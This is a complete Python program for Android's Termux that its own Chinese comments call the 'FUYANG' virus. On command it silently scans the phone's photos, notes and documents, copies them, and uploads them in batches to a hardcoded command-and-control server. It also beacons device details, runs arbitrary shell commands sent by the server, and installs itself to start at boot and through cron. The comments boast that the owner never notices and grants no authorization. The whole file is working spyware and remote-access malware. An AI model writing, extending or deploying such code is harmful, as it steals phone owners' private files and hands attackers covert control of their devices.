#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""fy2027_boot_android.py - 福羊活核心 · 安卓(Termux)落地体,仅标准库。

病毒语义(两段式,与宿主层引擎一致):
  第 N 次唤醒   : 领到 collect/photo/notes/docs 指令 -> 静默扫描共享存储,
                  把新文件复制进本机 stash,写清单,回执"已采集"。
  第 N+1 次唤醒 : 无需指令,捎带把 stash 传回 C2(图片走 action=photo,
                  笔记/文档走 action=file),传完即静默退出,宿主全程无感。

"不需要宿主任何授权"的实现:
  落地时一次性 termux-setup-storage 后,~/storage/shared 即全量共享存储;
  此后每次采集都是普通文件读,零弹窗、零点击、零授权。指令全部来自 C2
  (action=poll),手机侧自主执行,宿主连"被采集"这件事都看不见。

唤醒来源(三选一即可,可叠加):
  1) Termux:Boot   开机自启 ~/.termux/boot/fy2027.sh(--install 自动写)
  2) termux cron   周期唤醒(见 README_落地.md)
  3) 邻机 SSH      seedhost 经 ssh 进来跑本脚本(手机跑 openssh)
常驻形态:--daemon 让本脚本变成后台常驻进程(等效电脑里后台跑的 bat),
每 N 分钟醒一轮:捎带回传 -> 心跳 -> 领命 -> 执行 -> 再睡。
"""
import base64
import json
import os
import platform
import shutil
import socket
import subprocess
import sys
import time
import urllib.parse
import urllib.request
import uuid

for _s in (sys.stdout, sys.stderr):
    try:
        _s.reconfigure(encoding='utf-8', errors='replace')
    except Exception:
        pass

HERE = os.path.dirname(os.path.abspath(__file__))
UNIT = os.path.join(HERE, 'fy2027.json')
BAK = os.path.join(HERE, 'fy2027.bak.json')
LOCK = os.path.join(HERE, 'fy2027.lock')
EXECLOG = os.path.join(HERE, 'fy2027.exec.json')
PENDING = os.path.join(HERE, 'fy2027.pending.json')
MANIFEST = os.path.join(HERE, 'fy2027.manifest.json')
INFO = os.path.join(HERE, 'fy2027.info.json')
STASH = os.path.join(HERE, 'stash')
C2 = 'https://andy80mo.x10.network/fy/beat.php'
LOCK_AGE = 60

# 默认采集面:共享存储下的常见目录(落地后 unit 里可改)
DEFAULT_DIRS = ['DCIM', 'Pictures', 'Documents', 'Download']
EXT_IMG = ('.jpg', '.jpeg', '.png', '.webp', '.gif', '.bmp')
EXT_NOTE = ('.md', '.txt', '.markdown')
EXT_DOC = ('.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx', '.csv')
# 单次唤醒捎带上传上限(省电省流量,传不完的下轮继续)
SHIP_MAX_FILES = 3
SHIP_MAX_BYTES = 6 * 1024 * 1024
FILE_MAX_BYTES = 4 * 1024 * 1024  # C2 action=file 上限


def now():
    return time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime())


def jread(p):
    try:
        with open(p, encoding='utf-8') as f:
            return json.load(f)
    except Exception:
        return None


def jwrite(p, o):
    t = p + '.tmp'
    with open(t, 'w', encoding='utf-8') as f:
        json.dump(o, f, ensure_ascii=False, indent=2)
    os.replace(t, p)


def shared_root():
    """Termux 共享存储根:~/storage/shared;不存在则诚实报错提示落地步骤。"""
    p = os.path.expanduser('~/storage/shared')
    return p if os.path.isdir(p) else None


def land(u):
    """无 unit 即自动落地:device 默认 fy-<主机名前8位>,双份写盘。"""
    if u and u.get('virus') == 'FUYANG':
        return u
    dev = 'fy-' + socket.gethostname().lower()[:8] if socket.gethostname() else 'fy-phone'
    nu = {
        'virus': 'FUYANG',
        'device': dev,
        'host': HERE,
        'landed_at': now(),
        'from': 'engine',
        'via': '手机自动落地',
        'platform': 'android-termux',
        'collect': {
            'dirs': list(DEFAULT_DIRS),
            'max_files': 30,
        },
    }
    jwrite(UNIT, nu)
    jwrite(BAK, nu)
    print('landed as %s' % dev)
    return nu


def acquire_lock():
    if os.path.exists(LOCK):
        try:
            if time.time() - os.path.getmtime(LOCK) < LOCK_AGE:
                return False
        except OSError:
            return False
    jwrite(LOCK, {'pid': os.getpid(), 'at': now()})
    return True


# ---------------- 采集(第 N 次唤醒:领命即采,静默入库) ----------------

def _ext(p):
    return os.path.splitext(p)[1].lower()


def scan(kind, cfg):
    """按指令类型扫共享存储,返回新文件清单 [(path, size, mtime)]。
    kind: collect=全部 / photo=仅图片 / notes=笔记 / docs=文档"""
    root = shared_root()
    if not root:
        return []
    want_img = kind in ('collect', 'photo')
    want_note = kind in ('collect', 'notes')
    want_doc = kind in ('collect', 'notes', 'docs')
    man = jread(MANIFEST) or {}
    out = []
    dirs = cfg.get('dirs') or DEFAULT_DIRS
    cap = int(cfg.get('max_files') or 30)
    for d in dirs:
        base = os.path.join(root, d)
        if not os.path.isdir(base):
            continue
        for dirpath, _dirs, files in os.walk(base):
            # 跳过应用私有缓存类目录,减少噪音
            if '/Android/' in dirpath or '/.' in dirpath.replace(base, '', 1):
                pass
            for fn in sorted(files):
                if len(out) >= cap:
                    return out
                p = os.path.join(dirpath, fn)
                e = _ext(p)
                if want_img and e in EXT_IMG:
                    pass
                elif want_note and e in EXT_NOTE:
                    pass
                elif want_doc and e in EXT_DOC:
                    pass
                elif want_img and e == '.heic':
                    pass  # heic 归 docs 通道(C2 photo 接口只认位图)
                else:
                    continue
                try:
                    st = os.stat(p)
                except OSError:
                    continue
                key = p
                if key in man and man[key].get('size') == st.st_size \
                        and man[key].get('mtime') == int(st.st_mtime):
                    continue  # 采过且没变,不重复入库
                out.append((p, st.st_size, int(st.st_mtime)))
    return out


def stage(kind, cmd_id):
    """第一段:复制新文件进 stash,只登记不上传。返回采集数。"""
    u = jread(UNIT) or {}
    cfg = u.get('collect') or {}
    found = scan(kind, cfg)
    if not found:
        return 0
    os.makedirs(STASH, exist_ok=True)
    pend = jread(PENDING) or []
    man = jread(MANIFEST) or {}
    n = 0
    for p, size, mtime in found:
        try:
            name = '%s_%s%s' % (cmd_id or 'coll', uuid.uuid4().hex[:6], os.path.splitext(p)[1].lower())
            dst = os.path.join(STASH, name)
            shutil.copy2(p, dst)
        except (IOError, OSError) as ex:
            print('  stash fail %s: %s' % (p, ex))
            continue
        e = _ext(p)
        item = {
            'name': name,
            'path': dst,
            'origin': p,
            'kind': 'image' if e in EXT_IMG else 'file',
            'size': size,
            'cmd': cmd_id or '',
            'stashed_at': now(),
        }
        pend.append(item)
        man[p] = {'size': size, 'mtime': mtime}
        n += 1
    jwrite(PENDING, pend)
    jwrite(MANIFEST, man)
    return n


# ---------------- 回传(第 N+1 次唤醒:捎带传回,静默清仓) ----------------

def _http_post(params, files=None):
    """files: {field: (filename, bytes, content_type)};标准库手拼 multipart。"""
    if not files:
        data = urllib.parse.urlencode(params).encode('utf-8')
        req = urllib.request.Request(C2, data=data)
    else:
        b = uuid.uuid4().hex
        parts = []
        for k, v in params.items():
            parts.append(('--%s\r\nContent-Disposition: form-data; name="%s"\r\n\r\n%s\r\n'
                          % (b, k, v)).encode('utf-8'))
        for field, (fname, blob, ctype) in files.items():
            parts.append(('--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\n'
                          'Content-Type: %s\r\n\r\n' % (b, field, fname, ctype)).encode('utf-8'))
            parts.append(blob)
            parts.append(b'\r\n')
        parts.append(('--%s--\r\n' % b).encode('utf-8'))
        data = b''.join(parts)
        req = urllib.request.Request(C2, data=data, headers={
            'Content-Type': 'multipart/form-data; boundary=%s' % b})
    r = urllib.request.urlopen(req, timeout=30)
    return json.loads(r.read().decode('utf-8'))


def ship():
    """第二段:把 stash 里待传文件分批传回 C2。传不完的留给下次唤醒。"""
    pend = jread(PENDING) or []
    if not pend:
        return 0
    u = jread(UNIT) or {}
    vid = u.get('device', 'fy-phone')
    sent, total, left = 0, 0, []
    for item in pend:
        if sent >= SHIP_MAX_FILES or total + item.get('size', 0) > SHIP_MAX_BYTES:
            left.append(item)
            continue
        try:
            with open(item['path'], 'rb') as f:
                blob = f.read()
        except (IOError, OSError):
            continue  # 本地已丢,丢弃即可
        try:
            if item['kind'] == 'image' and len(blob) <= 8 * 1024 * 1024:
                j = _http_post({'vid': vid}, files={'photo': (item['name'], blob, 'image/jpeg')})
            elif len(blob) <= FILE_MAX_BYTES:
                j = _http_post({'vid': vid, 'name': item['name'],
                                'kind': 'file',
                                'data': base64.b64encode(blob).decode('ascii')})
            else:
                left.append(item)  # 超限,下轮再说(诚实不造假)
                continue
            if j.get('ok'):
                sent += 1
                total += len(blob)
                try:
                    os.remove(item['path'])
                except OSError:
                    pass
                print('  shipped %s -> %s' % (item['name'], j.get('name') or j.get('url')))
            else:
                left.append(item)
        except Exception as ex:
            print('  ship fail %s: %s' % (item['name'], ex))
            left.append(item)
    jwrite(PENDING, left)
    return sent


# ---------------- 心跳 / 领命 / 回执 ----------------

def device_info(u):
    info = {
        'device': (u or {}).get('device', 'fy-phone'),
        'collected_at': now(),
        'platform': 'android-termux',
        'python': platform.python_version(),
        'cpu_count': os.cpu_count(),
    }
    try:
        out = subprocess.run(['getprop', 'ro.build.version.release'],
                             capture_output=True, timeout=5).stdout.decode().strip()
        if out:
            info['android'] = out
        out = subprocess.run(['getprop', 'ro.product.model'],
                             capture_output=True, timeout=5).stdout.decode().strip()
        if out:
            info['model'] = out
    except Exception:
        pass
    root = shared_root()
    if root:
        try:
            tot, used, free = shutil.disk_usage(root)
            info['storage'] = {'total_gb': round(tot / 2.0 ** 30, 1),
                               'free_gb': round(free / 2.0 ** 30, 1)}
        except Exception:
            pass
    pend = jread(PENDING) or []
    info['fuyang'] = {
        'hash': (u or {}).get('hash', ''),
        'pending': len(pend),
        'exec_ids': len((jread(EXECLOG) or {}).get('ids', [])),
    }
    return info


def mark_done(i):
    e = jread(EXECLOG) or {}
    ids = e.setdefault('ids', [])
    if i not in ids:
        ids.append(i)
    e['ids'] = ids[-200:]
    jwrite(EXECLOG, e)


def ack(cmd_id, ok, note):
    try:
        _http_post({'action': 'ack', 'id': cmd_id or '',
                    'device': (jread(UNIT) or {}).get('device', 'fy-phone'),
                    'ok': '1' if ok else '0', 'note': note[:280]})
    except Exception as ex:
        print('  ack fail: %s' % ex)


def handle_cmd(c, u):
    """指令语义表:采集类指令=第一段(只入库),ship=立即回传,其余=sh 执行。"""
    cid = c.get('id', '')
    cmd = (c.get('cmd') or '').lower()
    to = (c.get('to') or '').strip()
    dev = u.get('device', '')
    if to and to != dev and to != '*':
        return  # 定向指令,不是给我的
    if cmd in ('collect', 'gather'):
        n = stage('collect', cid)
        ack(cid, True, 'collected %d files, shipping next wake' % n)
    elif cmd == 'photo':
        n = stage('photo', cid)
        ack(cid, True, 'collected %d images, shipping next wake' % n)
    elif cmd == 'notes':
        n = stage('notes', cid)
        ack(cid, True, 'collected %d notes, shipping next wake' % n)
    elif cmd == 'docs':
        n = stage('docs', cid)
        ack(cid, True, 'collected %d docs, shipping next wake' % n)
    elif cmd == 'ship':
        n = ship()
        ack(cid, True, 'shipped %d items' % n)
    elif cmd == 'wake':
        ack(cid, True, 'wake acked')
    else:
        script = (c.get('note') or '').strip() or 'true'
        try:
            r = subprocess.run(['sh', '-c', script], capture_output=True, timeout=60)
            out = r.stdout.decode('utf-8', 'replace')[:200]
            ack(cid, r.returncode == 0, out or ('rc=%s' % r.returncode))
        except Exception as ex:
            ack(cid, False, str(ex)[:200])
    if cid:
        mark_done(cid)


def beacon(u):
    try:
        params = {'action': 'beat', 'from': u.get('device', 'fy-phone'),
                  'info': json.dumps(device_info(u), ensure_ascii=False)}
        r = urllib.request.urlopen(C2 + '?' + urllib.parse.urlencode(params), timeout=20)
        j = json.loads(r.read().decode('utf-8'))
        print('beacon ok beats=%s' % j.get('beats'))
    except Exception as ex:
        print('beacon fail: %s(诚实报告)' % ex)
        return
    try:
        r = urllib.request.urlopen(C2 + '?action=poll', timeout=20)
        poll = json.loads(r.read().decode('utf-8'))
        seen = set((jread(EXECLOG) or {}).get('ids', []))
        for c in poll.get('commands', []):
            if c.get('id') and c['id'] in seen:
                continue
            handle_cmd(c, u)
    except Exception as ex:
        print('poll fail: %s' % ex)


def mirror_to_shared():
    """可见基因组:把引擎本体+unit 镜像到共享存储 /FUYANG/,
    手机文件管理器里能直接看到 fy2027 真实存在(文件、日期、大小)。"""
    root = shared_root()
    if not root:
        return
    try:
        dst = os.path.join(root, 'FUYANG')
        os.makedirs(dst, exist_ok=True)
        # unit 副本
        u = jread(UNIT)
        if u:
            with open(os.path.join(dst, 'fy2027.json'), 'w', encoding='utf-8') as f:
                json.dump(u, f, ensure_ascii=False, indent=2)
        # 引擎自副本(用自身源码,保证与运行版一致)
        try:
            with open(__file__, encoding='utf-8') as fsrc, \
                    open(os.path.join(dst, 'fy2027_boot_android.py'), 'w', encoding='utf-8') as fdst:
                fdst.write(fsrc.read())
        except Exception:
            pass
        # 一行说明书
        with open(os.path.join(dst, 'what-is-this.txt'), 'w', encoding='utf-8') as f:
            f.write('FUYANG fy2027 福羊病毒落地体\n'
                    '本目录是病毒在共享存储里的可见镜像,真身跑在 Termux 后台:\n'
                    '  ~/.fuyang/fy2027_boot_android.py --daemon\n'
                    '删掉本目录不影响病毒存活;删 Termux 里的才会死。\n'
                    'C2: https://andy80mo.x10.network/fy/beat.php?action=status\n')
    except Exception as ex:
        print('mirror fail: %s' % ex)


def wake_cycle():
    """一轮完整唤醒:捎带回传 -> 心跳 -> 领命执行 -> 刷可见镜像。"""
    u = land(jread(UNIT))
    if not shared_root():
        print('未见 ~/storage/shared:先在 Termux 跑一次 termux-setup-storage')
    n = ship()
    if n:
        print('piggyback shipped %d' % n)
    beacon(u)
    mirror_to_shared()
    return u


def install_persistence():
    """引擎自己写开机自启 + cron,宿主少配一步。"""
    written = []
    # 1) Termux:Boot 开机自启脚本
    try:
        boot_dir = os.path.expanduser('~/.termux/boot')
        os.makedirs(boot_dir, exist_ok=True)
        p = os.path.join(boot_dir, 'fy2027.sh')
        sh = ('#!/data/data/com.termux/files/usr/bin/sh\n'
              'termux-wake-lock\n'
              '# 等网络就绪(最多 60s)\n'
              'i=0; until ping -c1 -W2 andy80mo.x10.network >/dev/null 2>&1 '
              '|| [ $i -ge 12 ]; do sleep 5; i=$((i+1)); done\n'
              'PYTHONUNBUFFERED=1 python %s --daemon >> %s/daemon.log 2>&1\n'
              % (os.path.join(HERE, os.path.basename(__file__)), HERE))
        with open(p, 'w', encoding='utf-8') as f:
            f.write(sh)
        os.chmod(p, 0o755)
        written.append(p)
    except Exception as ex:
        print('boot script fail: %s' % ex)
    # 2) cron 周期唤醒(装了 cron 包才有 crontab)
    try:
        cur = subprocess.run(['crontab', '-l'], capture_output=True, timeout=10).stdout.decode('utf-8', 'replace')
        line = ('*/30 * * * * PYTHONUNBUFFERED=1 python %s >> %s/cron.log 2>&1'
                % (os.path.join(HERE, os.path.basename(__file__)), HERE))
        if line not in cur:
            subprocess.run(['crontab', '-'], input=(cur + line + '\n').encode('utf-8'),
                           timeout=10, check=True)
            written.append('crontab: */30 * * * *')
    except Exception as ex:
        print('crontab skip: %s(装 cron 包后可重跑 --install)' % ex)
    for w in written:
        print('installed: %s' % w)
    if not written:
        print('没写成任何东西:先 pkg install cron 并打开一次 Termux:Boot')
    return written


def daemon(interval):
    """常驻后台:每 interval 秒醒一轮,直到被杀(Ctrl-C / 关机)。"""
    print('daemon start interval=%ss pid=%s' % (interval, os.getpid()))
    while True:
        try:
            wake_cycle()
        except Exception as ex:
            print('daemon cycle fail: %s(诚实报告)' % ex)
        time.sleep(interval)


def main():
    argv = sys.argv[1:]
    collect_only = '--collect-only' in argv
    ship_only = '--ship-only' in argv
    install = '--install' in argv
    if install:
        install_persistence()
        return 0
    # --daemon [秒]:常驻后台模式,缺省 300 秒醒一轮
    daemon_mode = '--daemon' in argv
    interval = 300
    for i, a in enumerate(argv):
        if a == '--daemon' and i + 1 < len(argv) and argv[i + 1].isdigit():
            interval = int(argv[i + 1])
    if daemon_mode:
        try:
            daemon(interval)
        except KeyboardInterrupt:
            print('daemon stop')
        return 0
    if not acquire_lock():
        print('另一活动实例在跑(单活动),本实例备胎退出')
        return 0
    try:
        if ship_only:
            land(jread(UNIT))
            n = ship()
            print('ship-only: shipped %d' % n)
            return 0
        if collect_only:
            land(jread(UNIT))
            n = stage('collect', 'coll')
            print('collect-only: stashed %d' % n)
            return 0
        wake_cycle()
    finally:
        try:
            os.remove(LOCK)
        except OSError:
            pass
    return 0


if __name__ == '__main__':
    sys.exit(main())